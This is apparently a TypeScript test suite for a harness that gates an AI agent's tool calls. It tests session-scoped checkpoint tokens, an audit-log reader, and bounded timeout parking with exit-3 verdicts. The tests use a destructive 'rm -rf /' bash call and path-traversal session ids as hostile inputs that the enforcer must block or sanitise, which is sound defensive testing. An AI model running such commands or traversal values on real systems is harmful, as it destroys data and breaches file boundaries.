await test("audit sink override forces a deterministic session id (test seam)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_SESSION_ID: undefined, PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        _setAuditSessionIdForTest("sess-forced");
        sequenceEnforcer(pi as any);
        await handlers.session_start!();
        const startup = auditEntries.find((x) => x.event === "startup");
        equal(startup!.session_id, "sess-forced", "override drives a deterministic id for no-ctx test paths");
      },
    );
  } finally { auditRelease(); _setAuditSessionIdForTest(null); _resetStateForTest(); }
});

section("#378 per-session token-file scoping");

// #378: the token default is per-session — /tmp/parallel-check-token.json →
// /tmp/parallel-check-token.<sid>.json (sid = the ctx session id, the SAME
// value pi injects as PI_SESSION_ID into the checker's bash child env). The
// vendored checker (python + .sh) sanitizes identically (byte-wise), so
// writer and reader agree; these tests pin the enforcer side + the isolation
// property (session A's token never satisfies session B and vice versa).

await test("scopedTokenFilePath: null/empty/whitespace session → unscoped base (fallback contract)", () => {
  equal(scopedTokenFilePath(null), "/tmp/parallel-check-token.json");
  equal(scopedTokenFilePath(""), "/tmp/parallel-check-token.json");
  equal(scopedTokenFilePath("   "), "/tmp/parallel-check-token.json");
});

await test("scopedTokenFilePath: session suffix inserted before the extension — distinct per session", () => {
  equal(scopedTokenFilePath("sess-378a"), "/tmp/parallel-check-token.sess-378a.json");
  equal(scopedTokenFilePath("sess-378b"), "/tmp/parallel-check-token.sess-378b.json");
  ok(scopedTokenFilePath("sess-378a") !== scopedTokenFilePath("sess-378b"), "two sessions never share a path");
  // a custom base is respected (used by the checker-parity + test-mode wiring tests)
  equal(scopedTokenFilePath("s1", "/x/y/token.json"), "/x/y/token.s1.json");
  equal(scopedTokenFilePath("s1", "/x/y/token"), "/x/y/token.s1", "extension-less base gains a trailing .<sid>");
  equal(scopedTokenFilePath(null, "/x/y/custom.json"), "/x/y/custom.json");
});

await test("scopedTokenFilePath: hostile session ids are byte-sanitized (no path separator can ever reach the filename)", () => {
  // the BASE path legitimately contains separators — the assertion is that the
  // SCOPED suffix injects none: the last path segment carries only safe chars.
  equal(scopedTokenFilePath("sess/../../etc"), "/tmp/parallel-check-token.sess_.._.._etc.json");
  const last = scopedTokenFilePath("../evil").split("/").pop()!;
  ok(!last.includes("/"), "no separator reaches the filename segment");
  equal(scopedTokenFilePath("../evil"), "/tmp/parallel-check-token..._evil.json");
  equal(scopedTokenFilePath("a b"), "/tmp/parallel-check-token.a_b.json");
  equal(scopedTokenFilePath("sess\tid"), "/tmp/parallel-check-token.sess_id.json");
});

await test("scopedTokenFilePath: NON-ASCII input is BYTE-wise (multi-byte char → one '_' per utf-8 byte, checker tr parity)", () => {
  // 'é' = 0xC3 0xA9 → 2 bytes → 2 underscores. A code-point regex would emit
  // ONE underscore and drift from the checker's byte-wise tr — the #378 parity
  // contract pins two.
  equal(scopedTokenFilePath("sessé"), "/tmp/parallel-check-token.sess__.json");
  // NBSP (U+00A0 = 0xC2 0xA0) is NOT trimmed (trim is ASCII-whitespace-only on
  // all three sides) — it sanitizes to two underscores, matching python/bash.
  equal(scopedTokenFilePath("\u00a0sess\u00a0"), "/tmp/parallel-check-token.__sess__.json");
});

await test("tokenFile default scopes to the CAPTURED session id (test-mode base; observed via the none-found reason)", () => {
  _resetStateForTest();
  try {
    _setAuditSessionIdForTest("sess-scope-1");
    _setTokenFileForTest(null);
    const r = checkpointTokenOk(makeStep({ name: "check", gate: "checkpoint", token_phase: "plan" }));
    ok(!r.ok, "no token at the scoped path → block");
    ok(r.reason.includes("test-none/token.sess-scope-1.json"), "read default is the SESSION-scoped test-mode path (reason: " + r.reason + ")");
  } finally { _setTokenFileForTest(null); _resetStateForTest(); }
});

await test("tokenFile default WITHOUT a session id → unscoped test-mode base (no-session fallback)", () => {
  _resetStateForTest();
  try {
    _setTokenFileForTest(null);
    const r = checkpointTokenOk(makeStep({ name: "check", gate: "checkpoint", token_phase: "plan" }));
    ok(!r.ok, "no token → block");
    ok(r.reason.includes("test-none/token.json") && !r.reason.includes("test-none/token.sess-"),
      "no session id → unscoped read (reason: " + r.reason + ")");
  } finally { _setTokenFileForTest(null); _resetStateForTest(); }
});

await test("tokenFile: an explicit PARALLEL_CHECK_TOKEN_FILE env override is honored VERBATIM (never session-scoped)", async () => {
  _resetStateForTest();
  const d = tmpDir("tok378env");
  const p = join(d, "custom.json");
  writeFileSync(p, JSON.stringify({ verdict: "CLEAR", phase: "plan", repo: "test-repo", ts: new Date().toISOString() }));
  try {
    _setAuditSessionIdForTest("sess-scope-env");
    await withEnv({ PARALLEL_CHECK_TOKEN_FILE: p }, () => {
      _setTokenFileForTest(null);
      _setRepoForTest("test-repo");
      const r = checkpointTokenOk(makeStep({ name: "check", gate: "checkpoint", token_phase: "plan" }), { enforceBinding: true });
      ok(r.ok, "verbatim env-override token satisfies the checkpoint despite the captured session id");
    });
  } finally { _setTokenFileForTest(null); _setRepoForTest(null); _resetStateForTest(); }
});

await test("#378 cross-session isolation: A's scoped token does NOT satisfy B; B's own token does (no shared-path pass or clobber)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  const dir = "/tmp/sequence-enforcer-test-none";
  const fileA = join(dir, "token.sess-378-A.json");
  const fileB = join(dir, "token.sess-378-B.json");
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _setRepoForTest("test-repo");
      mkdirSync(dir, { recursive: true });
      // ── session A: a fresh gate session on the same machine ──
      const ctxA = { sessionManager: { getSessionId: () => "sess-378-A" } };
      await handlers.session_start!({ type: "session_start", reason: "startup" }, ctxA);
      _pushSkillForTest("/repo/skills/a/SKILL.md", checkpointSkillSteps(), 0);
      // A's checker run produced a CLEAR token at A's SCOPED default path.
      writeFileSync(fileA, JSON.stringify({ verdict: "CLEAR", phase: "plan", repo: "test-repo", ts: new Date().toISOString() }));
      const resA = await handlers.tool_call!({ toolName: "read", toolCallId: "a1", input: { path: "x" } }, ctxA);
      ok(!(resA && resA.block), "session A advances on ITS OWN scoped token");
      equal(_stackForTest()[0]!.stepIndex, 1, "A advanced past the checkpoint");
      // ── session B starts (fresh session_start resets stack state — mirrors a new process) ──
      const ctxB = { sessionManager: { getSessionId: () => "sess-378-B" } };
      await handlers.session_start!({ type: "session_start", reason: "startup" }, ctxB);
      _pushSkillForTest("/repo/skills/b/SKILL.md", checkpointSkillSteps(), 0);
      // A's token STILL lingers at A's scoped path — B must never see it.
      const blocked = await handlers.tool_call!({ toolName: "bash", toolCallId: "b1", input: { command: "rm -rf /" } }, ctxB);
      ok(blocked && blocked.block, "session B is BLOCKED — A's scoped token does not satisfy B (no cross-session pass)");
      ok(String(blocked.reason).includes("sess-378-B"), "the block reason names B's scoped path, not A's");
      equal(_stackForTest()[0]!.stepIndex, 0, "B did NOT advance on A's token");
      // B writes ITS OWN token → advances (same-repo concurrency both hold tokens, no clobber).
      writeFileSync(fileB, JSON.stringify({ verdict: "CLEAR", phase: "plan", repo: "test-repo", ts: new Date().toISOString() }));
      const resB = await handlers.tool_call!({ toolName: "read", toolCallId: "b2", input: { path: "x" } }, ctxB);
      ok(!(resB && resB.block), "session B advances on ITS OWN scoped token");
      equal(_stackForTest()[0]!.stepIndex, 1, "B advanced past the checkpoint on its own token");
    });
  } finally {
    try { rmSync(fileA, { force: true }); } catch { /* best-effort */ }
    try { rmSync(fileB, { force: true }); } catch { /* best-effort */ }
    auditRelease(); _setRepoForTest(null); _setTokenFileForTest(null); _resetStateForTest();
  }
});

section("#377 enforcement.jsonl reader");

function writeFixture(file: string, lines: string[]) {
  writeFileSync(file, lines.join("\n") + "\n", "utf-8");
}

await test("enforcementLogFile() resolves the real audit path via os.homedir()", () => {
  equal(enforcementLogFile(), join(homedir(), ".pi", "agent", "audit", "enforcement.jsonl"));
  ok(enforcementLogFile().startsWith(homedir()), "derived from os.homedir()");
});

await test("missing file → empty result, zero skipped (tolerant)", () => {
  const r = readEnforcementLog({ file: join(tmpDir("reader-missing"), "enforcement.jsonl") });
  equal(r.entries.length, 0);
  equal(r.skipped, 0);
});

await test("parses valid lines in file order; blank + malformed lines counted as skipped", () => {
  const file = join(tmpDir("reader-parse"), "enforcement.jsonl");
  writeFixture(file, [
    JSON.stringify({ ts: "2026-08-30T01:00:00.000Z", event: "startup", mode: "warn", session_id: "s1" }),
    "",
    "not-json{{{",
    JSON.stringify({ ts: "2026-08-30T02:00:00.000Z", event: "blocked", skill: "/x", session_id: "s2" }),
    JSON.stringify({ ts: "2026-08-30T03:00:00.000Z", event: "allowed", session_id: null }),
  ]);
  const r = readEnforcementLog({ file });
  equal(r.skipped, 1, "only the malformed line is skipped (blank ignored)");
  equal(r.entries.length, 3, "three valid lines parsed");
  equal(r.entries[0]!.event, "startup");
  equal(r.entries[1]!.session_id, "s2");
  equal(r.entries[2]!.session_id, null);
  ok(r.entries[0]!.ts < r.entries[1]!.ts, "file order preserved (chronological)");
});

await test("events filter narrows to the named event(s)", () => {
  const file = join(tmpDir("reader-events"), "enforcement.jsonl");
  writeFixture(file, [
    JSON.stringify({ ts: "2026-08-30T01:00:00.000Z", event: "startup", session_id: "s1" }),
    JSON.stringify({ ts: "2026-08-30T02:00:00.000Z", event: "warn_blocked", session_id: "s1" }),
    JSON.stringify({ ts: "2026-08-30T03:00:00.000Z", event: "blocked", session_id: "s1" }),
  ]);
  const r = readEnforcementLog({ file, events: ["startup", "blocked"] });
  equal(r.entries.length, 2);
  ok(r.entries.every((x) => x.event === "startup" || x.event === "blocked"));
});

await test("events: [] is documented as NO event filter (returns all)", () => {
  const file = join(tmpDir("reader-events-empty"), "enforcement.jsonl");
  writeFixture(file, [
    JSON.stringify({ ts: "2026-08-30T01:00:00.000Z", event: "startup", session_id: "s1" }),
    JSON.stringify({ ts: "2026-08-30T02:00:00.000Z", event: "blocked", session_id: "s2" }),
  ]);
  const r = readEnforcementLog({ file, events: [] });
  equal(r.entries.length, 2, "empty events array = unfiltered (documented semantics)");
});

await test("fail-closed filter input: limit <= 0 and unparseable since return empty (never silently unfiltered)", () => {
  const file = join(tmpDir("reader-failclosed"), "enforcement.jsonl");
  writeFixture(file, [
    JSON.stringify({ ts: "2026-08-30T01:00:00.000Z", event: "startup", session_id: "a" }),
    JSON.stringify({ ts: "2026-08-30T02:00:00.000Z", event: "startup", session_id: "b" }),
  ]);
  // limit 0 / negative → empty, never "no cap"
  equal(readEnforcementLog({ file, limit: 0 }).entries.length, 0, "limit 0 → empty");
  equal(readEnforcementLog({ file, limit: -3 }).entries.length, 0, "negative limit → empty");
  equal(readEnforcementLog({ file, limit: NaN }).entries.length, 0, "limit NaN → empty (NaN <= 0 is false — bare <= 0 would silently drop the cap)");
  equal(readEnforcementLog({ file, limit: Infinity }).entries.length, 0, "limit Infinity → empty (Infinity > 0 is true — requires an isFinite guard)");
  equal(readEnforcementLog({ file, limit: -Infinity }).entries.length, 0, "limit -Infinity → empty");
  // unparseable since → empty, never "every entry since the beginning"
  const bad = readEnforcementLog({ file, since: "not-a-date" });
  equal(bad.entries.length, 0, "unparseable since → empty (fail-closed for the #357-16 gate)");
  equal(bad.skipped, 0);
});

await test("sessionId filter includes exact matches and excludes null + pre-#377 (missing key) lines", () => {
  const file = join(tmpDir("reader-session"), "enforcement.jsonl");
  writeFixture(file, [
    JSON.stringify({ ts: "2026-08-30T01:00:00.000Z", event: "startup", session_id: "want-1" }),
    JSON.stringify({ ts: "2026-08-30T02:00:00.000Z", event: "startup", session_id: null }),
    // pre-#377 line: no session_id key at all
    JSON.stringify({ ts: "2026-08-30T03:00:00.000Z", event: "startup" }),
    JSON.stringify({ ts: "2026-08-30T04:00:00.000Z", event: "startup", session_id: "other" }),
  ]);
  const r = readEnforcementLog({ file, sessionId: "want-1" });
  equal(r.entries.length, 1);
  equal(r.entries[0]!.session_id, "want-1");
});

await test("since filter is inclusive on ISO ts", () => {
  const file = join(tmpDir("reader-since"), "enforcement.jsonl");
  writeFixture(file, [
    JSON.stringify({ ts: "2026-08-30T01:00:00.000Z", event: "startup", session_id: "a" }),
    JSON.stringify({ ts: "2026-08-30T02:00:00.000Z", event: "startup", session_id: "b" }),
  ]);
  const r = readEnforcementLog({ file, since: "2026-08-30T02:00:00.000Z" });
  equal(r.entries.length, 1);
  equal(r.entries[0]!.session_id, "b", "boundary ts included (inclusive since)");
});

await test("limit returns the most recent N matching entries", () => {
  const file = join(tmpDir("reader-limit"), "enforcement.jsonl");
  writeFixture(file, [
    JSON.stringify({ ts: "2026-08-30T01:00:00.000Z", event: "startup", session_id: "a" }),
    JSON.stringify({ ts: "2026-08-30T02:00:00.000Z", event: "startup", session_id: "b" }),
    JSON.stringify({ ts: "2026-08-30T03:00:00.000Z", event: "startup", session_id: "c" }),
    JSON.stringify({ ts: "2026-08-30T04:00:00.000Z", event: "startup", session_id: "d" }),
  ]);
  const r = readEnforcementLog({ file, limit: 2 });
  equal(r.entries.length, 2);
  equal(r.entries[0]!.session_id, "c", "limit keeps the most recent entries");
  equal(r.entries[1]!.session_id, "d");
});

await test("reader is the swarm-side positive-audit gate primitive: startup sessions since a ts", () => {
  const file = join(tmpDir("reader-gate"), "enforcement.jsonl");
  writeFixture(file, [
    JSON.stringify({ ts: "2026-08-30T01:00:00.000Z", event: "startup", mode: "gate", session_id: "pre" }),
    JSON.stringify({ ts: "2026-08-30T02:00:00.000Z", event: "startup", mode: "warn", session_id: "post1" }),
    JSON.stringify({ ts: "2026-08-30T03:00:00.000Z", event: "startup", mode: "warn", session_id: "post2" }),
  ]);
  // #357 criterion 16: name exactly which sessions started after a deploy ts.
  const r = readEnforcementLog({ file, since: "2026-08-30T02:00:00.000Z", events: ["startup"] });
  const ids = r.entries.map((x) => x.session_id).sort();
  deepEqual(ids, ["post1", "post2"], "post-deploy startup sessions are named exactly");
});

// ── #1770 — a park is bounded, named and coalesced ───────────────────
// MEASURED 2026-10-24: a baseline lane logged twelve identical
// `Sequence timeout — parking "…/commit-workflow/SKILL.md" at step 0` lines in one
// hour with 0 commits and 0 dirty files, and sat with no verdict and no `.rc`.
// The fleet audit log held 195 `timeout_park` rows — 188 at step 0, where both
// parked skills declare `gate: auto` (150 commit-workflow, 45 code-review; one
// session parked 45× in 8h40m). `gate: auto` blocks no tool in any mode
// (`getExpectedToolsForStep` → `{allow: [], block: []}`), so a step-0 park
// preserved a state no gate reads and produced ONLY the busy-looking log line.
section("#1770 — sequence park: ungated never parks, gated is bounded + named");

const AUTO_THEN_VERIFIER = (): Step[] => [
  makeStep({ name: "preflight_checks", gate: "auto" }),
  makeStep({ name: "dispatch_reviewers", gate: "verifier" }),
];

await test("#1770.1 a step with gate:auto never parks — 12 idle windows = ONE liveness line, no verdict, no exit", async () => {
  _resetStateForTest();
  auditCapture();
  const { pi, handlers } = fakePi();
  const d = tmpDir("parkauto");
  const { wt } = makeWorktreeSkill(
    d,
    `---\nname: parkfixture\nsteps:\n  - name: preflight_checks\n    type: skill\n    gate: auto\n` +
      `  - name: dispatch_reviewers\n    type: skill\n    gate: verifier\n---\n`,
  );
  const savedCwd = process.cwd();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        // REAL activation: the read TOOL reads the skill (exactly what the
        // measured lane did once before falling back to cat/head/grep).
        process.chdir(wt);
        captureStart();
        try {
          await handlers.tool_call!({ toolName: "read", toolCallId: "t0", input: { path: join(wt, "SKILL.md") } });
          // the read finishes: no tool call is left in flight (else the idle clock is suppressed)
          await handlers.tool_result!({ toolName: "read", toolCallId: "t0", content: [] } as any);
          ok(logs.some((l) => l.includes("📖 Activated")), "pre-state: the skill is on the stack at step 0");
          for (let i = 0; i < 12; i++) handleSequenceTimeout();
        } finally {
          captureStop();
          process.chdir(savedCwd);
        }
      },
    );
    equal(logs.filter((l) => l.includes("parking")).length, 0, "ZERO park lines at a step that blocks nothing (was 12)");
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, "no verdict — there is no gate here to be unsatisfiable");
    // Review cycle 1 (finding 5): the class must not go SILENT — one coalesced
    // liveness line per idle episode, explicitly labelled as NOT a gate stall.
    equal(logs.filter((l) => l.includes("💤 Idle")).length, 1, "ONE coalesced idle line for 12 idle windows (not 12)");
    ok(/declares NO gate, so nothing is blocked/.test(logs.join("\n")), "the line says plainly that no gate is holding the lane");
    equal(auditEntries.filter((e) => e.event === "timeout_park").length, 0, "ZERO timeout_park rows (was 12)");
    equal(auditEntries.filter((e) => e.event === "timeout_idle_ungated").length, 1, "one ungated-idle row (the fleet liveness signal)");
    equal(_exitRequestsForTest().length, 0, "an ungated idle step never ends the lane");
    equal(_stackForTest()[0]!.stepIndex, 0, "state untouched");
    equal(logs.filter((l) => l.includes("popping")).length, 0, "print mode still never pops the sequence");
  } finally { auditRelease(); }
});

await test("#1770.2 a GATED step: 1 named park, coalesced repeats, then SEQUENCE-GATE-UNSATISFIABLE + exit 3 at the cap", async () => {
  _resetStateForTest();
  auditCapture();
  const { pi, handlers } = fakePi();
  let shutdowns = 0;
  sequenceEnforcer(pi as any);
  const ctx = { sessionManager: { getSessionId: () => "s-1770" }, shutdown: () => { shutdowns++; } };
  await handlers.session_start!({}, ctx);
  try {
    _pushSkillForTest("/repo/skills/demo/SKILL.md", AUTO_THEN_VERIFIER(), 1);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, () => {
      captureStart();
      try {
        handleSequenceTimeout(); // park 1 — the ONE line that names the cause
        const afterFirst = timerCbs.length;
        equal(logs.filter((l) => l.includes("parking")).length, 1, "the first park is logged");
        ok(logs[0]!.includes("dispatch_reviewers"), "the line names the step");
        ok(logs[0]!.includes("gate: verifier"), "the line names the gate");
        ok(/WHY IT CANNOT ADVANCE BY WAITING: .*terminal reviewer result/.test(logs[0]!), "the line names WHY it can never pass");
        ok(/REMEDY: .*task_collect/.test(logs[0]!), "the line names WHAT to do instead");
        handleSequenceTimeout(); // park 2 — coalesced: no line, no row
        equal(logs.filter((l) => l.includes("parking")).length, 1, "park 2 is COALESCED (still one line)");
        equal(timerCbs.length, afterFirst + 1, "park 2 re-arms the timer silently");
        handleSequenceTimeout(); // park 3 — cap: the verdict
      } finally { captureStop(); }
    });
    const verdicts = logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE"));
    equal(verdicts.length, 1, "exactly ONE verdict line a monitor can grep");
    ok(verdicts[0]!.includes("3 idle windows"), "the verdict carries the COUNT (repeats are coalesced, not lost)");
    
    ok(verdicts[0]!.includes("dispatch_reviewers") && verdicts[0]!.includes("gate: verifier"), "the verdict names the step + gate");
    ok(/no advance at this step for \d+ min/.test(verdicts[0]!), "the step idle time is stated as MEASURED elapsed time");
    ok(/no tool call for \d+ min/.test(verdicts[0]!), "and the last-activity time is separately measured");
    equal(logs.length, 5, "5 lines for the whole stall (1 park + 4 verdict) — NOT one per idle window");
    const rows = auditEntries.filter((e) => e.event === "timeout_park");
    equal(rows.length, 1, "one park row, not one per idle window");
    equal(rows[0]!.parks, 1);
    equal(rows[0]!.cap, SEQUENCE_PARK_CAP);
    ok(String(rows[0]!.cause).includes("terminal reviewer result"), "the row carries the derived cause");
    const unsat = auditEntries.filter((e) => e.event === "sequence_gate_unsatisfiable");
    equal(unsat.length, 1, "the verdict is durably recorded");
    equal(unsat[0]!.step, 1);
    equal(unsat[0]!.parks, 3);
    equal(unsat[0]!.gate, "verifier");
    ok(Number.isFinite(Number(unsat[0]!.step_min)) && Number(unsat[0]!.idle_min) >= 0);
    // Review cycle 1 (finding 2): pi's print mode binds NO shutdown handler, so
    // ctx.shutdown() alone was a no-op. The exit is a real process.exit(3),
    // observed here through the test seam that records the request instead.
    deepEqual(_exitRequestsForTest(), [3], "the lane REQUESTS a real exit 3 — a stalled gate is TERMINAL, not a silent wait");
    // a 4th window must add NOTHING: no re-park, no re-verdict, no re-arm
    const linesBefore = logs.length, rowsBefore = auditEntries.length, timersBefore = timerCbs.length;
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, () => {
      captureStart();
      try { handleSequenceTimeout(); } finally { captureStop(); }
    });
    equal(logs.length, 0, "a post-verdict window logs nothing");
    equal(auditEntries.length, rowsBefore, "a post-verdict window writes nothing");
    equal(timerCbs.length, timersBefore + 1, "a post-verdict window re-arms (so a host that swallows process.exit is never left with no watchdog) but produces nothing");
    equal(linesBefore, 5, "(line count unchanged by the 4th window)");
    equal(shutdowns, 0, "shutdown is only attempted on the real (non-test) exit path");
  } finally { auditRelease(); }
});

await test("#1770.3 the cause is DERIVED from the step's gate — four gates, four different causes", () => {
  const verifier = parkDiagnosis(makeStep({ name: "g", gate: "verifier" }), "warn");
  const checkpoint = parkDiagnosis(makeStep({ name: "g", gate: "checkpoint", token_phase: "implement" }), "gate");
  const empty = parkDiagnosis(makeStep({ name: "g", gate: "" }), "warn");
  const unknown = parkDiagnosis(makeStep({ name: "g", gate: "weird" }), "warn");
  ok(verifier.cause.includes("terminal reviewer result") && verifier.remedy.includes("task_collect"));
  ok(checkpoint.cause.includes("parallel_work_check") && checkpoint.cause.includes("implement"));
  ok(checkpoint.remedy.includes("parallel_work_check"), "the checkpoint remedy is a runnable checker invocation");
  ok(empty.cause.includes("declares NO gate"), "an empty gate is its own cause, never folded into 'auto'");
  ok(unknown.cause.includes("weird"), "an unknown gate is NAMED, not guessed");
  equal(
    new Set([verifier.cause, checkpoint.cause, empty.cause, unknown.cause]).size, 4,
    "one cause per gate — a single generic timeout string would collapse these to 1",
  );
});

await test("#1770.4 the cap is PER SESSION — parks from the previous session cannot end the next one", async () => {
  _resetStateForTest();
  auditCapture();
  const { pi, handlers } = fakePi();
  sequenceEnforcer(pi as any);
  const ctx = { sessionManager: { getSessionId: () => "s-1770b" }, shutdown: () => { /* no-op */ } };
  try {
    await handlers.session_start!({}, ctx);
    _pushSkillForTest("/repo/skills/demo/SKILL.md", AUTO_THEN_VERIFIER(), 1);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, () => {
      handleSequenceTimeout();
      handleSequenceTimeout(); // two parks: one short of the cap
    });
    // a NEW session starts (pi reuses the module scope across /new /resume /fork)
    await handlers.session_start!({ reason: "new" } as any, ctx);
    _pushSkillForTest("/repo/skills/demo/SKILL.md", AUTO_THEN_VERIFIER(), 1);
    captureStart();
    try {
      await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, () => { handleSequenceTimeout(); });
    } finally { captureStop(); }
    equal(logs.filter((l) => l.includes("parking")).length, 1, "session 2 parks AGAIN (count restarted at 1, not capped by session 1)");
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, "no premature verdict in the new session");
    equal(_exitRequestsForTest().length, 0);
  } finally { auditRelease(); }
});

await test("#1770.5 interactive mode is unchanged: an idle auto-step sequence still POPS, with no verdict and no exit", async () => {
  _resetStateForTest();
  _pushSkillForTest("/repo/skills/parent/SKILL.md", [makeStep({ name: "a" }), makeStep({ name: "b" })], 0);
  _pushSkillForTest("/repo/skills/auto-first/SKILL.md", AUTO_THEN_VERIFIER(), 0);
  await withEnv({ PI_MODE: undefined }, () => {
    captureStart();
    try { handleSequenceTimeout(); } finally { captureStop(); }
  });
  equal(_stackForTest().length, 1, "the idle child is popped (stale-sequence cleanup is untouched)");
  equal(_stackForTest()[0]!.path, "/repo/skills/parent/SKILL.md");
  equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, "no verdict in an interactive session");
  equal(_exitRequestsForTest().length, 0, "and never an exit request: an interactive session is a human's");
});

await test("#1770.6 an EMPTY gate is NOT 'auto' — it blocks destructive ops and cannot auto-advance, so it still parks and is named", async () => {
  _resetStateForTest();
  auditCapture();
  try {
    _pushSkillForTest("/repo/skills/empty-gate/SKILL.md", [makeStep({ name: "work_phase", gate: "" })], 0);
    // pre-state: the engine treats an empty gate as the BLOCKING standard work phase
    deepEqual(getExpectedToolsForStep(makeStep({ name: "work_phase", gate: "" })).allow, [], "no allow-list");
    ok(
      validateToolCall("bash", "git commit -m x", makeStep({ name: "work_phase", gate: "" }), "gate").block,
      "pre-state: an empty gate BLOCKS the destructive op — so it must never be skipped as ungated",
    );
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, () => {
      captureStart();
      try { handleSequenceTimeout(); } finally { captureStop(); }
    });
    equal(logs.filter((l) => l.includes("parking")).length, 1, "it parks — an empty gate is not a phase with nothing to enforce");
    ok(/declares NO gate/.test(logs.join("\n")), "the line names the missing gate as the cause");
    ok(!logs.join("\n").includes("(gate: auto)"), "it is never mislabeled 'auto'");
    ok(parkDiagnosis(makeStep({ name: "w", gate: "" }), "gate").cause.includes("declares NO gate"));
  } finally { auditRelease(); }
});

await test("#1770.7 a tool call IN FLIGHT is not idle — a 30-min reviewer dispatch is never failed as a stall", async () => {
  _resetStateForTest();
  auditCapture();
  const { pi, handlers } = fakePi();
  sequenceEnforcer(pi as any);
  try {
    // the pure rule: suppressed while a call is younger than the bound, resumed after
    ok(parkSuppressedByInFlight(1), "an outstanding call suppresses the idle clock");
    ok(parkSuppressedByInFlight(3), "…and so do three of them (a parallel dispatch counts once per call)");
    ok(!parkSuppressedByInFlight(0), "no call outstanding → not suppressed");

    _pushSkillForTest("/repo/skills/demo/SKILL.md", AUTO_THEN_VERIFIER(), 1);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, async () => {
      // a reviewer dispatch: tool_call with NO tool_result for the whole window
      await handlers.tool_call!({ toolName: "task", toolCallId: "reviewer-1", input: { prompt: "review" } });
      captureStart();
      try { for (let i = 0; i < 3; i++) handleSequenceTimeout(); } finally { captureStop(); }
    });
    equal(logs.filter((l) => l.includes("parking")).length, 0, "no park while the dispatch is in flight");
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, "no verdict — the lane is WORKING, not stalled");
    equal(_exitRequestsForTest().length, 0, "and the lane is not ended");
  } finally { auditRelease(); }
});

await test("#1770.8 a CHECKPOINT park is bounded too (print only) — the gate that blocks every git op cannot sit forever with rc 0", async () => {
  _resetStateForTest();
  auditCapture();
  const { pi, handlers } = fakePi();
  sequenceEnforcer(pi as any);
  try {
    _pushSkillForTest(
      "/repo/skills/ckpt/SKILL.md",
      [makeStep({ name: "implement", gate: "checkpoint", token_phase: "implement" })],
      0,
    );
    _stackForTest()[0]!.stepStartedAt = Date.now() - 60 * 60 * 1000; // backdate: the wall-clock stall is real
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate" }, () => {
      captureStart();
      try { for (let i = 0; i < 3; i++) handleSequenceTimeout(); } finally { captureStop(); }
    });
    const verdicts = logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE"));
    equal(verdicts.length, 1, "a checkpoint stalled in a print lane now produces the verdict (was: one park line, forever, rc 0)");
    ok(verdicts[0]!.includes("gate: checkpoint"), "the verdict names the checkpoint gate");
    ok(/parallel_work_check/.test(logs.join("\n")), "and the runnable checker remedy (parkDiagnosis's checkpoint branch is now LIVE)");
    deepEqual(_exitRequestsForTest(), [3], "exit 3 at the blocking gate too");
    equal(auditEntries.filter((e) => e.event === "checkpoint_block_recovery").length, 1, "the pre-existing one-shot park still fired exactly once");
    equal(auditEntries.filter((e) => e.event === "sequence_gate_unsatisfiable").length, 1);
  } finally { auditRelease(); }
});

await test("#1770.9 the bound is about SILENCE: a lane that keeps calling tools is never parked, however long the step stays current", async () => {
  _resetStateForTest();
  auditCapture();
  const { pi, handlers } = fakePi();
  sequenceEnforcer(pi as any);
  try {
    await handlers.session_start!({}, { sessionManager: { getSessionId: () => "s-1770c" } });
    _pushSkillForTest("/repo/skills/demo/SKILL.md", AUTO_THEN_VERIFIER(), 1);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, async () => {
      captureStart();
      try {
        // 30 windows, each followed by tool activity: a call that cannot advance
        // the step is still ACTIVITY, and activity is what the enforcer may not
        // punish (review cycle 4, finding 1: a counter driven by timer fires
        // counts silences, so a "total" bound was inert here and lethal to the
        // lane that polls a reviewer).
        for (let i = 0; i < 30; i++) {
          await handlers.tool_result!({ toolName: "read", toolCallId: `r${i}`, content: [] } as any);
          handleSequenceTimeout();
        }
      } finally { captureStop(); }
    });
    equal(logs.filter((l) => l.includes("parking")).length, 1, "the park line is announced ONCE per activation-step (it means 'one silent window so far'), never once per window");
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, "no verdict for a lane that is calling tools");
    equal(_exitRequestsForTest().length, 0, "and it is never ended");
    // …while a genuinely SILENT lane still reaches the bound (the class this fixes)
    _resetStateForTest();
    auditCapture();
    _pushSkillForTest("/repo/skills/demo/SKILL.md", AUTO_THEN_VERIFIER(), 1);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, () => {
      captureStart();
      try { for (let i = 0; i < 3; i++) handleSequenceTimeout(); } finally { captureStop(); }
    });
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 1, "3 silent windows → the verdict");
    equal(auditEntries.filter((e) => e.event === "timeout_park").length, 1, "one park row (announced once per activation-step)");
    deepEqual(_exitRequestsForTest(), [3]);
  } finally { auditRelease(); }
});

